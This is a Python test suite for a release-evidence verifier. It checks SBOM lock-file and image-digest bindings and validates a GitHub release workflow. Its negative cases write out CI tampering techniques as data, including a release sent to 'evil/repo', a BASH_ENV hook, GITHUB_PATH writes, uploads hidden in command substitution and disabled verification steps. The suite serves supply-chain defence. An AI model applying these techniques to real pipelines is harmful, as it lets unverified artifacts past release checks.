                digest_comps[(comp["name"], comp["version"], props["beluga:image-digest"])] = comp
                self.assertEqual(comp["hashes"], [{"alg": "SHA-256", "content": props["beluga:image-digest"][7:]}])
            else:
                self.assertEqual(props["beluga:image-pinning"], "tag-only")
                self.assertNotIn("hashes", comp)
                self.assertNotIn("beluga:image-digest", props)
                self.assertFalse(any(k[:2] == (comp["name"], comp["version"]) for k in digest_comps))
        self.assertTrue(deployed <= set(digest_comps), deployed - set(digest_comps))
        busybox = [c for k, c in digest_comps.items() if k[0] == "busybox"]
        self.assertEqual(len(busybox), 1)  # a `<path> IMAGE <pin>` record
        self.assertIn("scripts/cluster/10-dnsmasq.sh IMAGE",
                      {p["name"]: p["value"] for p in busybox[0]["properties"]}["beluga:image-pin-records"])

    def test_fixture_image_pins(self):
        comps = {c["bom-ref"]: {p["name"]: p["value"] for p in c["properties"]}
                 for c in sbom.versions_image_components(self.versions)}
        self.assertEqual(comps["image-pin:ghcr.io/y/z:2.0@sha256:" + "b" * 64]["beluga:image-pin-records"], "deployed")
        self.assertEqual(comps["image-pin:python:3@sha256:" + "c" * 64]["beluga:image-pin-records"],
                         "images/bar/Dockerfile FROM")
        self.assertEqual(comps["image-pin:quay.io/x/app:1.2.3"]["beluga:image-pinning"], "tag-only")

    def test_bundle_sbom_carries_bindings_and_verifies_against_a_matching_tree(self):
        self.build()
        bom = self.sbom_of()
        sources = [p["value"] for c in bom["components"] for p in c["properties"] if p["name"] == "beluga:source"]
        self.assertIn(sbom.LOCK_SOURCE, sources)
        self.assertIn(sbom.VERSIONS_PIN_SOURCE, sources)
        bundle.verify(self.out, None, self.tmp, allow_local_build=True, dependency_root=self.lock_copy())

    def test_tampered_lock_file_in_checkout_fails(self):
        self.build()
        deps = self.lock_copy()
        with (deps / "requirements-ci.txt").open("a", encoding="utf-8") as fh:
            fh.write("# tampered\n")
        with self.assertRaisesRegex(bundle.EvidenceError, r"lock file bindings.*differing \['lock-file:requirements-ci.txt'\]"):
            bundle.verify(self.out, None, self.tmp, allow_local_build=True, dependency_root=deps)

    def test_added_or_removed_lock_file_in_checkout_fails(self):
        self.build()
        deps = self.lock_copy()
        (deps / "demo/extra").mkdir(parents=True)
        (deps / "demo/extra/requirements.txt").write_text("x==1 --hash=sha256:" + "a" * 64 + "\n", encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, r"missing \['lock-file:demo/extra/requirements.txt'\]"):
            bundle.verify(self.out, None, self.tmp, allow_local_build=True, dependency_root=deps)
        (deps / "demo/extra/requirements.txt").unlink()
        (deps / "requirements-dbt-ci.txt").unlink()
        with self.assertRaisesRegex(bundle.EvidenceError, r"unexpected \['lock-file:requirements-dbt-ci.txt'\]"):
            bundle.verify(self.out, None, self.tmp, allow_local_build=True, dependency_root=deps)

    def test_tampered_or_dropped_lock_binding_in_sbom_fails(self):
        self.build()
        original = self.sbom_of()
        bom = json.loads(json.dumps(original))
        lock = next(c for c in bom["components"] if c["bom-ref"] == "lock-file:manager/package-lock.json")
        lock["hashes"][0]["content"] = "0" * 64
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, r"differing \['lock-file:manager/package-lock.json'\]"):
            self.verify(self.out)
        bom = json.loads(json.dumps(original))
        bom["components"] = [c for c in bom["components"] if c["bom-ref"] != "lock-file:manager/package-lock.json"]
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, r"missing \['lock-file:manager/package-lock.json'\]"):
            self.verify(self.out)
        bom = json.loads(json.dumps(original))
        bom["components"] = [c for c in bom["components"] if not c["bom-ref"].startswith("lock-file:")]
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, "binds no dependency lock file"):
            self.verify(self.out)

    def test_missing_or_substituted_image_digest_fails(self):
        self.build()
        original = self.sbom_of()
        ref = "image-pin:ghcr.io/y/z:2.0@sha256:" + "b" * 64
        bom = json.loads(json.dumps(original))
        next(c for c in bom["components"] if c["bom-ref"] == ref).pop("hashes")
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, "hashes do not match its digest"):
            self.verify(self.out)
        bom = json.loads(json.dumps(original))
        bom["components"] = [c for c in bom["components"] if c["bom-ref"] != ref]
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, r"image pin bindings.*missing \['" + re.escape(ref)):
            self.verify(self.out)
        # a tag-only image must not be given an invented digest
        bom = json.loads(json.dumps(original))
        next(c for c in bom["components"] if c["bom-ref"] == "image-pin:quay.io/x/app:1.2.3")["hashes"] = [
            {"alg": "SHA-256", "content": "e" * 64}]
        self.write_sbom(bom)
        with self.assertRaisesRegex(bundle.EvidenceError, "hashes do not match its digest"):
            self.verify(self.out)
        # the checked-out VERSIONS.md pins a different digest than the shipped SBOM
        self.write_sbom(original)
        self.versions.write_text(VERSIONS.replace("b" * 64, "d" * 64), encoding="utf-8")
        with self.assertRaisesRegex(bundle.EvidenceError, "bindings do not match the checkout"):
            self.verify(self.out)

    def test_sbom_without_any_image_digest_pin_fails_closed(self):
        self.versions.write_text(VERSIONS.split("| Bar |")[0], encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "no repo:tag@sha256 image pin"):
            sbom.versions_image_components(self.versions)
        with self.assertRaisesRegex(ValueError, "no repo:tag@sha256 image pin"):  # the bundle's own SbomError class
            self.build()
        self.assertFalse(self.out.exists())

    def test_lock_tree_without_a_required_lock_class_fails_closed(self):
        deps = self.lock_copy()
        (deps / "configs/upstream-artifacts.sha256").unlink()
        with self.assertRaisesRegex(sbom.SbomError, "no upstream-artifact dependency lock file"):
            sbom.lock_file_components(deps, self.versions)
        deps = self.lock_copy()
        (deps / "scripts/ci/bootstrap-upstream-images.yaml").unlink()
        with self.assertRaisesRegex(sbom.SbomError, "bootstrap-upstream-images.yaml"):
            sbom.lock_file_components(deps, self.versions)

    def workflow(self, text):
        path = self.tmp / "release.yml"
        path.write_text(text, encoding="utf-8")
        return path

    def test_real_release_workflow_attests_sha256sums_and_every_asset(self):
        bundle.check_release_workflow()
        proc = subprocess.run([sys.executable, str(ROOT / "scripts/release/evidence_bundle.py"), "check-workflow"],
                              capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_release_workflow_not_attesting_sha256sums_fails(self):
        real = (ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8")
        subject = "          subject-path: dist/evidence/*\n"
        loop = "          for f in dist/evidence/*; do\n"
        self.assertEqual(real.count(subject), 1)
        self.assertEqual(real.count(loop), 1)
        cases = {
            "checksums file only": real.replace(subject, "          subject-checksums: dist/evidence/SHA256SUMS\n"),
            "both inputs": real.replace(subject, subject + "          subject-checksums: dist/evidence/SHA256SUMS\n"),
            "narrower glob": real.replace(subject, "          subject-path: dist/evidence/*.json\n"),
            "explicit list without SHA256SUMS": real.replace(
                subject, "          subject-path: |\n            dist/evidence/sbom.cdx.json\n"
                         "            dist/evidence/manifest.json\n"),
            "verify loop narrowed": real.replace(loop, "          for f in dist/evidence/*.json; do\n"),
            "no attestation": real.replace("actions/attest-build-provenance@", "actions/upload-artifact@"),
        }
        for name, text in cases.items():
            with self.subTest(name):
                self.assertNotEqual(text, real)
                with self.assertRaises(bundle.EvidenceError):
                    bundle.check_release_workflow(self.workflow(text))
        attest_start = real.index("      # D-UPS-27 (#103): every file of the bundle directory")
        attest_end = real.index("      - name: Verify provenance attestation")
        offline = "      - name: Verify release evidence bundle offline\n        run: make release-evidence-verify\n\n"
        moved = real[:attest_end].replace(offline, "") + offline + real[attest_end:]
        self.assertNotEqual(moved, real)
        with self.assertRaisesRegex(bundle.EvidenceError, "before the attestation"):
            bundle.check_release_workflow(self.workflow(moved))
        self.assertLess(attest_start, attest_end)

    def test_release_workflow_publishing_more_than_the_attested_set_fails(self):
        """D-UPS-27 follow-up: only the attested, verified `dist/evidence/*` is published; nothing can skip the checks."""
        real = (ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8")
        create = '            gh release create "$RELEASE_VERSION" dist/evidence/* \\\n'
        verify = '              --source-ref "refs/tags/${RELEASE_VERSION}"\n'
        subject = "          subject-path: dist/evidence/*\n"
        attest_name = "      - name: Attest build provenance\n"
        verify_name = "      - name: Verify provenance attestation\n"
        offline = "      - name: Verify release evidence bundle offline\n        run: make release-evidence-verify\n"
        publish = "      - name: Publish GitHub release\n"
        for needle in (create, verify, subject, attest_name, verify_name, offline, publish):
            self.assertEqual(real.count(needle), 1, needle)
        upload_step = ("      - name: Upload extra\n        env:\n          GH_TOKEN: ${{ github.token }}\n"
                       "        run: gh release upload \"$RELEASE_VERSION\" other.bin\n\n")
        rewrite_step = "      - name: Touch bundle\n        run: cp other.bin dist/evidence/sbom.cdx.json\n\n"
        cases = {
            "extra release asset": real.replace(create, create.replace("dist/evidence/*", "dist/evidence/* dist/extra.tar.gz")),
            "extra asset as flag value-less word": real.replace("--generate-notes\n", "--generate-notes other.bin\n"),
            "release to another repo": real.replace("--generate-notes\n", "--generate-notes --repo evil/repo\n"),
            "separate upload step in the gate job": real.replace("      - name: shellcheck + helm lint\n",
                                                                 upload_step + "      - name: shellcheck + helm lint\n"),
            "upload step after publish": real + "\n" + upload_step.rstrip("\n") + "\n",
            "upload inside the publish script": real.replace(
                "          set -euo pipefail\n          git remote add",
                "          set -euo pipefail\n          gh release upload \"$RELEASE_VERSION\" other.bin\n          git remote add"),
            "upload in a gate script": real.replace("        run: make lint\n",
                                                    "        run: make lint && gh release upload v1 other.bin\n"),
            "upload hidden in substitution": real.replace("        run: make lint\n",
                                                          "        run: echo \"$(gh  release   upload v1 x)\"\n"),
            "quoted subcommand past the text backstop": real.replace(
                "        run: make lint\n", "        run: gh 'release' \"upload\" v1 other.bin\n"),
            "writing gh api past the text backstop": real.replace(
                "        run: make lint\n", "        run: gh api --method PATCH \"$URL\"\n"),
            "release edit": real.replace("        run: make lint\n", "        run: gh release edit v1 --draft\n"),
            "gh api upload": real.replace("        run: make lint\n",
                                          "        run: gh api -X POST repos/o/r/releases/1/assets\n"),
            "release action": real.replace(publish, "      - name: Extra\n        uses: softprops/action-gh-release@v2\n\n"
                                           + publish),
            "second create": real.replace("        run: make lint\n", "        run: gh release create v9 x\n"),
            "|| true after verify": real.replace(verify, verify.rstrip("\n") + " || true\n"),
            "|| : after verify": real.replace(verify, verify.rstrip("\n") + " || :\n"),
            "set +e in verify": real.replace("          set -euo pipefail\n          # Every published",
                                             "          set -euo pipefail\n          set +e\n          # Every published"),
            "verify without set -e": real.replace("          set -euo pipefail\n          # Every published",
                                                  "          # Every published"),
            "if false on attest": real.replace(attest_name, attest_name + "        if: false\n"),
            "if on verify": real.replace(verify_name, verify_name + "        if: success()\n"),
            "continue-on-error on attest": real.replace(attest_name, attest_name + "        continue-on-error: true\n"),
            "continue-on-error on verify": real.replace(verify_name, verify_name + "        continue-on-error: true\n"),
            "if on offline verify": real.replace(offline, offline.replace("        run:", "        if: false\n        run:")),
            "if on publish": real.replace(publish, publish + "        if: always()\n"),
            "push-to-registry": real.replace(subject, subject + "          push-to-registry: true\n"),
            "show-summary": real.replace(subject, subject + "          show-summary: false\n"),
            "rewrite between offline verify and attest": real.replace(attest_name, rewrite_step + attest_name),
            "rewrite between attest and verify": real.replace(verify_name, rewrite_step + verify_name),
            "rewrite between verify and publish": real.replace(publish, rewrite_step + publish),
            "rewrite inside publish": real.replace(
                "          set -euo pipefail\n          git remote add",
                "          set -euo pipefail\n          cp other.bin dist/evidence/NOTICE\n          git remote add"),
            "redirect into bundle inside publish": real.replace(
                "          set -euo pipefail\n          git remote add",
                "          set -euo pipefail\n          echo x > dist/evidence/NOTICE\n          git remote add"),
            "cd inside publish": real.replace(
                "          set -euo pipefail\n          git remote add",
                "          set -euo pipefail\n          cd /tmp/other\n          git remote add"),
            "working-directory on publish": real.replace(publish, publish + "        working-directory: /tmp\n"),
            "BASH_ENV hook": real.replace("      RELEASE_COMMIT: ${{ github.sha }}\n",
                                          "      RELEASE_COMMIT: ${{ github.sha }}\n      BASH_ENV: /tmp/hook\n"),
            "GITHUB_PATH write": real.replace("        run: make release-evidence\n",
                                              "        run: make release-evidence && echo /tmp >> \"$GITHUB_PATH\"\n"),
            "defaults shell": real.replace("jobs:\n", "defaults:\n  run:\n    shell: bash {0}\njobs:\n", 1),
            "unclosed quote in a run script": real.replace("        run: make lint\n", "        run: echo \"x\n"),
            "extra job": real + "\n  extra:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n",
            "job container on release": real.replace("  release:\n    needs: gate\n",
                                                     "  release:\n    needs: gate\n    container: alpine:3\n"),
            "python shell in release job": real.replace("        run: make release-evidence\n",
                                                        "        shell: python\n        run: make release-evidence\n"),
            "custom shell in release job": real.replace("        run: make release-evidence\n",
                                                        "        shell: sh -e {0}\n        run: make release-evidence\n"),
            "local action in release job": real.replace("      - name: Build release evidence bundle\n",
                                                        "      - name: Local\n        uses: ./.github/actions/x\n\n"
                                                        "      - name: Build release evidence bundle\n"),
            # #662 review follow-up: keys are compared case-insensitively, Docker actions, services and padded `uses:`.
            "capitalised Container on release": real.replace("  release:\n    needs: gate\n",
                                                             "  release:\n    needs: gate\n    Container: alpine:3\n"),
            "capitalised Needs on release job": real.replace("  release:\n    needs: gate\n",
                                                        "  release:\n    Needs: gate\n"),
            "capitalised Uses local action": real.replace("      - name: Build release evidence bundle\n",
                                                          "      - name: Local\n        Uses: ./.github/actions/x\n\n"
                                                          "      - name: Build release evidence bundle\n"),
            "capitalised If on attest": real.replace(attest_name, attest_name + "        If: false\n"),
            "docker action in release job": real.replace("      - name: Build release evidence bundle\n",
                                                         "      - name: Docker\n        uses: docker://alpine:3\n\n"
                                                         "      - name: Build release evidence bundle\n"),
            "upper-case docker scheme": real.replace("      - name: Build release evidence bundle\n",
                                                     "      - name: Docker\n        uses: DOCKER://alpine:3\n\n"
                                                     "      - name: Build release evidence bundle\n"),
            "services on release": real.replace("  release:\n    needs: gate\n",
                                                "  release:\n    needs: gate\n    services:\n      db:\n"
                                                "        image: alpine:3\n"),
            "padded local action": real.replace("      - name: Build release evidence bundle\n",
                                                "      - name: Local\n        uses: \"  ./.github/actions/x\"\n\n"
                                                "      - name: Build release evidence bundle\n"),
            "padded docker action": real.replace("      - name: Build release evidence bundle\n",
                                                 "      - name: Docker\n        uses: \" docker://alpine:3\"\n\n"
                                                 "      - name: Build release evidence bundle\n"),
            "padded release action": real.replace(publish, "      - name: Extra\n        uses: \" softprops/action-gh-release@v2\"\n\n"
                                                  + publish),
        }
        for name, text in cases.items():
            with self.subTest(name):
                self.assertNotEqual(text, real)
                with self.assertRaises(bundle.EvidenceError):
                    bundle.check_release_workflow(self.workflow(text))
        # A padded but otherwise exact attest `uses:` is still recognised as the attestation step.
        attest_uses = "        uses: actions/attest-build-provenance@"
        self.assertEqual(real.count(attest_uses), 1)
        line_end = real.index("\n", real.index(attest_uses))
        value = real[real.index(attest_uses) + len("        uses: "):line_end].split(" #")[0]
        padded = real[:real.index(attest_uses)] + f'        uses: "  {value} "' + real[line_end:]
        self.assertNotEqual(padded, real)
        bundle.check_release_workflow(self.workflow(padded))
        # The same parser keeps the real shape: quoting, flags given as --flag=value and a trailing comment stay valid.
        same = real.replace("--title \"$RELEASE_VERSION\"", "--title=\"$RELEASE_VERSION\"")
        self.assertNotEqual(same, real)
        bundle.check_release_workflow(self.workflow(same))
        # An explicit `shell: bash` on an unguarded release step stays valid.
        bash = real.replace("        run: make release-evidence\n", "        shell: bash\n        run: make release-evidence\n")
        self.assertNotEqual(bash, real)
        bundle.check_release_workflow(self.workflow(bash))

    def test_release_workflow_needs_the_trivy_download_before_the_build(self):
        """#31: the release job bundles the gate's hand-off of the verified sast run, downloaded before the build."""
        real = (ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8")
        start = real.index("      # #31: the gate's hand-off artifact of this run")
        end = real.index("      - name: Build release evidence bundle\n")
        download = real[start:end]
        self.assertIn("actions/download-artifact@", download)
        build_step = "      - name: Build release evidence bundle\n        run: make release-evidence\n\n"
        self.assertEqual(real.count(build_step), 1)
        offline = "      - name: Verify release evidence bundle offline\n"
        cases = {
            "download removed": real[:start] + real[end:],
            "download after the build": (real[:start] + real[end:]).replace(offline, download + offline),
            "build after the offline verify": real.replace(build_step, "").replace(
                "      - name: Attest build provenance\n", build_step + "      - name: Attest build provenance\n"),
            "no build": real.replace(build_step, ""),
            "second download": real.replace(build_step, download + build_step),
            "download from another run": real.replace("          name: release-sast-evidence\n          path: sast-evidence\n",
                                                      "          name: release-sast-evidence\n          path: sast-evidence\n"
                                                      "          run-id: '1'\n          github-token: ${{ github.token }}\n"),
            "download to another path": real.replace("          path: sast-evidence\n", "          path: other\n"),
            "download skippable": real.replace("      - name: Download Trivy reports from the gate job\n",
                                               "      - name: Download Trivy reports from the gate job\n"
                                               "        continue-on-error: true\n"),
        }
        for name, text in cases.items():
            with self.subTest(name):
                self.assertNotEqual(text, real)
                with self.assertRaises(bundle.EvidenceError):
                    bundle.check_release_workflow(self.workflow(text))

    def test_release_workflow_gate_hands_over_the_verified_run(self):
        """#31: the gate downloads by the run id verify_required_checks selected; no new token permission."""
        import yaml
        doc = yaml.safe_load((ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8"))
        gate, release = doc["jobs"]["gate"], doc["jobs"]["release"]
        self.assertEqual(gate["permissions"], {"contents": "read", "actions": "read"})
        self.assertEqual(release["permissions"], {"contents": "write", "id-token": "write", "attestations": "write"})
        names = [step.get("name") for step in gate["steps"]]
        sast = gate["steps"][names.index("Verify vulnerability scan checks passed for tagged commit")]
        self.assertEqual(sast["id"], "sast")
        self.assertIn("--identity-out", sast["run"])
        dl = gate["steps"][names.index("Download Trivy reports of the verified SAST run")]
        self.assertEqual(dl["with"]["run-id"], "${{ steps.sast.outputs.run_id }}")
        self.assertEqual(dl["with"]["pattern"], "sast-trivy-*")
        check = names.index("Check Trivy reports of the verified SAST run")
        up = gate["steps"][names.index("Hand Trivy reports to the release job")]
        self.assertEqual(up["with"]["name"], "release-sast-evidence")
        self.assertLess(names.index("Install PyYAML"), check)
        self.assertLess(names.index("Download Trivy reports of the verified SAST run"), check)
        self.assertLess(check, names.index("Hand Trivy reports to the release job"))


class UpstreamImageTests(Fixture):
    """#666: every image a locked upstream artifact declares is a container component, and verify recomputes the set."""

    INVENTORY = "scripts/ci/bootstrap-upstream-images.yaml"
    quarantine = ProvenanceClosureTests.quarantine
    lock_copy = ProvenanceClosureTests.lock_copy
    sbom_of = ProvenanceClosureTests.sbom_of
    write_sbom = ProvenanceClosureTests.write_sbom

    def declared(self):
        """Read the real inventory independently of the generator: reference -> artifacts not behind an overlay."""
        import yaml
        out = {}
        for entry in yaml.safe_load((ROOT / self.INVENTORY).read_text(encoding="utf-8"))["artifacts"]:
            if not entry.get("overridden_by"):
                for ref in entry["images"]:
                    out.setdefault(ref, set()).add(entry["url"])
        return out

    @staticmethod
    def props(comp, name):
        return [p["value"] for p in comp["properties"] if p["name"] == name]

    def by_reference(self, bom):
        return {self.props(c, "beluga:image-reference")[0]: c for c in bom["components"]
                if self.props(c, "beluga:upstream-declared-by")}

    def real_bom(self, root=ROOT):
        return sbom.build_bom("v1.2.3", COMMIT, self.versions, self.policy, RENDERED, dependency_root=root)

    def edit_inventory(self, root, edit):
        import yaml
        path = root / self.INVENTORY
        data = yaml.safe_load(path.read_text(encoding="utf-8"))
        edit(data)
        path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")

    def test_components_equal_the_inventory_minus_overrides(self):
        declared = self.declared()
        shipped = self.by_reference(self.real_bom())
        self.assertEqual(set(shipped), set(declared))
        for ref, comp in shipped.items():
            with self.subTest(ref=ref):
                self.assertEqual(comp["type"], "container")
                self.assertEqual(comp["bom-ref"], "upstream-image:" + ref)
                self.assertEqual(self.props(comp, "beluga:upstream-declared-by"), sorted(declared[ref]))
                self.assertIn("not evidence that it is deployed", self.props(comp, "beluga:upstream-declaration")[0])
                if "@" in ref:
                    digest = ref.split("@", 1)[1]
                    self.assertEqual(comp["hashes"], [{"alg": "SHA-256", "content": digest[7:]}])
                    self.assertEqual(self.props(comp, "beluga:image-pinning"), ["digest"])
                else:
                    self.assertNotIn("hashes", comp)
                    self.assertEqual(self.props(comp, "beluga:image-digest"), [])
                    self.assertEqual(self.props(comp, "beluga:image-pinning"), ["tag-only"])
        self.assertTrue(any("@" in ref for ref in shipped) and any("@" not in ref for ref in shipped))

    def test_reference_already_a_component_is_annotated_not_duplicated(self):
        root = self.lock_copy()
        both = ["quay.io/x/app:1.2.3", "python:3@sha256:" + "c" * 64]  # rendered chart / VERSIONS.md record
        self.edit_inventory(root, lambda d: d["artifacts"][0]["images"].extend(both))
        bom = self.real_bom(root)
        refs = [r for c in bom["components"] for r in self.props(c, "beluga:image-reference")]
        shipped = self.by_reference(bom)
        self.assertEqual(shipped[both[0]]["bom-ref"], "image:" + both[0])  # rendered wins over the VERSIONS.md pin
        self.assertEqual(shipped[both[1]]["bom-ref"], "image-pin:" + both[1])
        self.assertNotIn("upstream-image:" + both[0], [c["bom-ref"] for c in bom["components"]])
        self.assertEqual(refs.count(both[1]), 1)
        bundle.check_component_set(bom, sbom, self.versions, self.policy, root)

    def test_order_does_not_depend_on_the_inventory_order(self):
        root = self.lock_copy()
        first = self.real_bom(root)
        def reverse(data):
            data["artifacts"].reverse()
            for entry in data["artifacts"]:
                entry["images"] = list(reversed(entry["images"]))
        self.edit_inventory(root, reverse)
        second = self.real_bom(root)
        pick = lambda bom: [c for c in bom["components"] if self.props(c, "beluga:upstream-declared-by")]
        self.assertEqual(pick(first), pick(second))

    def test_missing_extra_or_altered_component_fails_verify(self):
        self.build(rendered=RENDERED + "    - image: quay.io/strimzi/operator:1.3.1\n")  # already a component
        self.verify(self.out)
        original = self.sbom_of()
        tag_only = next(r for r in sorted(self.declared()) if "@" not in r and r.startswith("quay.io/jetstack/"))
        pinned = next(r for r in sorted(self.declared()) if "@" in r)
        ref = "upstream-image:" + tag_only
        merged = "image:quay.io/strimzi/operator:1.3.1"

        def comp(bom, bom_ref):
            return next(c for c in bom["components"] if c["bom-ref"] == bom_ref)

        def drop_annotation(bom):
            comp(bom, merged)["properties"] = [p for p in comp(bom, merged)["properties"]
                                               if not p["name"].startswith("beluga:upstream-")]

        def extra(bom):
            clone = json.loads(json.dumps(comp(bom, ref)).replace(tag_only, "quay.io/extra/image:1"))
            bom["components"].append(clone)

        cases = {
            "removed": (lambda b: b["components"].remove(comp(b, ref)), r"missing \['" + re.escape(ref)),
            "added": (extra, r"unexpected \['upstream-image:quay.io/extra/image:1"),
            "renamed": (lambda b: comp(b, ref).update(version="9.9.9"), r"differing \['" + re.escape(ref)),
            "source artifact altered": (
                lambda b: next(p for p in comp(b, ref)["properties"]
                               if p["name"] == "beluga:upstream-declared-by").update(value="https://example.org/x"),
                r"differing \['" + re.escape(ref)),
            "invented digest": (
                lambda b: comp(b, ref).update(hashes=[{"alg": "SHA-256", "content": "e" * 64}]),
                "hashes do not match its digest"),
            "digest dropped": (lambda b: comp(b, "upstream-image:" + pinned).pop("hashes"),
                               "hashes do not match its digest"),
            "merged annotation removed": (drop_annotation, r"differing \['" + re.escape(merged)),
            "merged component removed": (lambda b: b["components"].remove(comp(b, merged)),
                                         r"missing \['upstream-image:quay.io/strimzi/operator"),
        }
        for label, (edit, message) in cases.items():
            with self.subTest(label=label):
                bom = json.loads(json.dumps(original))
                edit(bom)
                self.write_sbom(bom)
                with self.assertRaisesRegex(bundle.EvidenceError, message):
                    self.verify(self.out)

    def test_missing_empty_or_malformed_inventory_fails(self):
        self.build()
        import yaml
        real = (ROOT / self.INVENTORY).read_text(encoding="utf-8")
        data = yaml.safe_load(real)
        untagged = json.loads(json.dumps(data))
        untagged["artifacts"][0]["images"].append("quay.io/x/untagged")
        bad_digest = json.loads(json.dumps(data))
        bad_digest["artifacts"][0]["images"].append("quay.io/x/app@sha256:abc")
        no_images = json.loads(json.dumps(data))
        for entry in no_images["artifacts"]:
            entry["images"] = []
        unhashable = json.loads(json.dumps(data))
        unhashable["artifacts"][0]["url"] = ["x"]
        stale = json.loads(json.dumps(data))
        stale["artifacts"][0]["sha256"] = "0" * 64
        partial = {"artifacts": data["artifacts"][1:]}
        cases = {"missing": None, "empty file": "", "empty list": "artifacts: []\n", "not yaml": "artifacts: [\n",
                 "not a mapping": "- a\n", "untagged": json.dumps(untagged), "bad digest": json.dumps(bad_digest),
                 "no images": json.dumps(no_images), "unhashable url": json.dumps(unhashable),
                 "stale sha256": json.dumps(stale), "lock entry not listed": json.dumps(partial)}
        for label, text in cases.items():
            with self.subTest(label=label):
                root = self.lock_copy()
                path = root / self.INVENTORY
                if text is None:
                    path.unlink()
                else:
                    path.write_text(text, encoding="utf-8")
                with self.assertRaisesRegex(sbom.SbomError, "bootstrap-upstream-images|untagged|digest|tag or digest"):
                    sbom.upstream_image_declarations(root)
                with self.assertRaises(bundle.EvidenceError):
                    bundle.check_component_set(self.sbom_of(), sbom, self.versions, self.policy, root)

    def test_any_component_outside_the_regenerated_set_fails_verify(self):
        self.build()
        original = self.sbom_of()
        speaker = "upstream-image:quay.io/metallb/speaker:v0.16.2"
        ref = "quay.io/metallb/speaker:v0.16.2@sha256:" + "a" * 64
        inventory = {"name": "beluga:source", "value": self.INVENTORY}
        helm = {"name": "beluga:source", "value": "helm-template"}

        def forged(sources, bom_ref="x:1"):
            return {"type": "container", "bom-ref": bom_ref, "name": "quay.io/metallb/speaker", "version": "v0.16.2",
                    "hashes": [{"alg": "SHA-256", "content": "a" * 64}],
                    "properties": [{"name": "beluga:image-reference", "value": ref},
                                   {"name": "beluga:image-digest", "value": "sha256:" + "a" * 64},
                                   {"name": "beluga:image-pinning", "value": "digest"}, *sources]}

        def comp(bom, bom_ref):
            return next(c for c in bom["components"] if c["bom-ref"] == bom_ref)

        def add(component):
            return lambda bom: bom["components"].append(component)

        cases = {
            "inventory source": add(forged([inventory])),
            "no source": add(forged([])),
            "unknown source": add(forged([{"name": "beluga:source", "value": "elsewhere"}])),
            "source with whitespace": add(forged([{"name": "beluga:source", "value": " " + self.INVENTORY}])),
            "source case variant": add(forged([{"name": "beluga:source", "value": self.INVENTORY.upper()}])),
            "mixed sources, inventory first": add(forged([inventory, helm])),
            "mixed sources, inventory last": add(forged([helm, inventory])),
            "duplicated source": lambda b: comp(b, speaker)["properties"].append(dict(inventory)),
            "duplicate bom-ref": add(forged([inventory], speaker)),
            "renamed real component": lambda b: comp(b, speaker).update({"bom-ref": "x:2", "name": "evil/name"}),
            "nested component": lambda b: next(c for c in b["components"] if c["bom-ref"].startswith("image:")
                                               ).update(components=[forged([inventory])]),
            "annotation on a non-image component": lambda b: next(
                c for c in b["components"] if c["bom-ref"].startswith("lock-file:"))["properties"].append(
                    {"name": "beluga:upstream-declared-by", "value": "https://example.org/x"}),
            "forged library": add({"type": "library", "bom-ref": "pypi:evil@1:x", "name": "evil", "version": "1",
                                   "properties": [{"name": "beluga:source", "value": "requirements-ci.txt"}]}),
        }
        for label, edit in cases.items():
            with self.subTest(label=label):
                bom = json.loads(json.dumps(original))
                edit(bom)
                self.write_sbom(bom)
                with self.assertRaises(bundle.EvidenceError):
                    self.verify(self.out)
        self.write_sbom(original)
        self.verify(self.out)

    def test_duplicate_inventory_key_fails(self):
        root = self.lock_copy()
        path = root / self.INVENTORY
        text = path.read_text(encoding="utf-8")
        anchor = "      - quay.io/frrouting/frr:10.6.2\n"
        self.assertEqual(text.count(anchor), 1)
        path.write_text(text.replace(anchor, anchor + "    images: []\n"), encoding="utf-8")
        with self.assertRaisesRegex(sbom.SbomError, "duplicate key 'images'"):
            sbom.upstream_image_declarations(root)


if __name__ == "__main__":
    unittest.main()
